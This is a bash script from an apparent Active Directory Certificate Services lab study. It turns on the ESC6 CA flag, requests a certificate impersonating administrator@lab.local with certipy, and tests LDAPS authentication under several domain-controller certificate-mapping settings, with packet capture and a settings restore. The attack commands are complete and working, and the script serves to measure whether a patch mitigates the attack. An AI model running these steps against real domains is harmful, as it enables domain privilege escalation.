#!/usr/bin/env bash
# R3b block 4a addendum: the plain ESC6 certificate under CMM 0x18 on the 707
# pair, which the ESC6 post still lists as not measured on 707. Same pcap
# attribution as rows 15/81.
set -uo pipefail
BR="${BR:-patched-0707}"
. "$(dirname "$0")/../r3/lib.sh"
OUT="$BASE/evidence/03-attacks/esc6/block4a"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
kali "mkdir -p /tmp/r3/$BR"
LOG="$OUT/15b-707-run.log"; : > "$LOG"
lg() { log "$*" | tee -a "$LOG"; }

wait_crl() { local d=$(( $(date +%s) + 1200 )) out
  while [ "$(date +%s)" -lt "$d" ]; do
    out=$(gc "$CA01_NAME" 120000 -Command "\$t=(Get-Item 'C:\Windows\System32\CertSrv\CertEnroll\LAB-CA01-CA.crl' -ErrorAction SilentlyContinue).LastWriteTime; certutil -CRL | Out-Null; \$t2=(Get-Item 'C:\Windows\System32\CertSrv\CertEnroll\LAB-CA01-CA.crl' -ErrorAction SilentlyContinue).LastWriteTime; if (\$t2 -and \$t2 -gt (Get-Date).AddMinutes(-3)) {'CA_WARM'} else {'CA_COLD'}")
    printf '%s' "$out" | grep -q CA_WARM && { lg "CA warm"; return 0; }
    lg "CA cold, 45s"; sleep 45
  done; return 1; }

req_retry() { local out="$1"; shift; local i
  for i in $(seq 1 8); do
    req_user "$out" "$@"
    kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0
    lg "  req $out attempt $i not issued"; sleep 60
  done; return 1; }

ldaps_capture() { local pfx="$1" tag="$2"
  kali "cd /tmp/r3/$BR && rm -f $tag.pcap $tag-clientcert.txt; (timeout 150 sh -c 'echo kali | sudo -S tcpdump -i eth1 -U -w $tag.pcap tcp port 636' >/dev/null 2>&1 &); sleep 4; printf 'whoami\\nexit\\n' | timeout 120 certipy auth -pfx $pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-$tag.txt 2>&1; echo RC=\$? >> ldap-$tag.txt; sleep 4; echo kali | sudo -S pkill -f $tag.pcap >/dev/null 2>&1; sleep 1; tshark -r $tag.pcap -Y 'tls.handshake.type==11 && ip.src==10.0.0.50' -T fields -e x509af.serialNumber -e x509sat.printableString 2>/dev/null | head -4 > $tag-clientcert.txt; echo PCAP_CLIENT_SERIALS=\$(tr '\n' '|' < $tag-clientcert.txt) >> ldap-$tag.txt"
}

cell() { local pfx="$1" cmm="$2" tag="$3" t0 t1
  lg "cell $tag CMM $cmm"
  set_dc 2 "$cmm" "$tag" | tail -3 | tee -a "$LOG"
  t0=$(gc "$DC01_NAME" 60000 -Command "Get-Date -Format 'dd/MM/yyyy HH:mm:ss'" | tr -d '\r' | grep -aE '^[0-9]{2}/' | tail -1)
  ldaps_capture "$pfx" "$tag"
  t1=$(gc "$DC01_NAME" 60000 -Command "Get-Date -Format 'dd/MM/yyyy HH:mm:ss'" | tr -d '\r' | grep -aE '^[0-9]{2}/' | tail -1)
  kali "echo DC_TIME_WINDOW=$t0..$t1 >> ldap-$tag.txt"
  lg "  dc time: $t0 .. $t1"
  lg "  state: $(grep -aE 'after_scbe|after_cmm_hex' "$OUT/state-dc-$tag.txt" 2>/dev/null | tr '\n' ' ')"
  lg "  result: $(kali "grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=' ldap-$tag.txt | head -3 | tr '\n' ' '")"
  lg "  pcap: $(kali "cat $tag-clientcert.txt 2>/dev/null | tr '\n' ' '")"
}

lg "1. DC SCBE=2, CA flag on"
set_dc 2 '' 4a707-scbe2 | tail -2 | tee -a "$LOG"
set_ca 0x35014E off 4a707-flag-on | tail -3 | tee -a "$LOG"
grep -aE 'module_EditFlags_hex|bit_0x40000|certsrv_status' "$OUT/state-ca-4a707-flag-on.txt" 2>/dev/null | tee -a "$LOG"
wait_crl || lg "CRL warm wait failed"

lg "2. plain ESC6 cert"
req_retry plain707 -upn administrator@lab.local && lg "plain707 issued"
cert_inspect plain707
kali "cat plain707-carrier.txt; openssl x509 -in plain707.pem -noout -serial -subject -ext subjectAltName 2>/dev/null" | tee -a "$LOG"

lg "3. CMM 0x18 / 0x4 / 0x1F"
for cmm in 0x18 0x4 0x1F; do cell plain707.pfx "$cmm" "plain707-cmm-$cmm"; done

lg "4. restore"
set_ca 0x31014E off 4a707-flag-off norestart | tail -2 | tee -a "$LOG"
set_dc 2 0x18 4a707-restore | tail -2 | tee -a "$LOG"

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali-707" 2>/dev/null || true
{
  echo "plain ESC6 cert under CMM on 707, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  grep -aE 'module_EditFlags|bit_0x40000' "$OUT/state-ca-4a707-flag-on.txt" 2>/dev/null
  cat "$OUT/kali-707/plain707-carrier.txt" 2>/dev/null
  for t in plain707-cmm-0x18 plain707-cmm-0x4 plain707-cmm-0x1F; do
    echo "--- $t ---"
    grep -aE 'after_scbe|after_cmm_hex' "$OUT/state-dc-$t.txt" 2>/dev/null
    grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=|PCAP_CLIENT_SERIALS|DC_TIME_WINDOW' "$OUT/kali-707/ldap-$t.txt" 2>/dev/null | head -7
  done
} > "$OUT/summary-707.txt"
cat "$OUT/summary-707.txt"
echo "RESULT: ITEM15B_707_DONE"
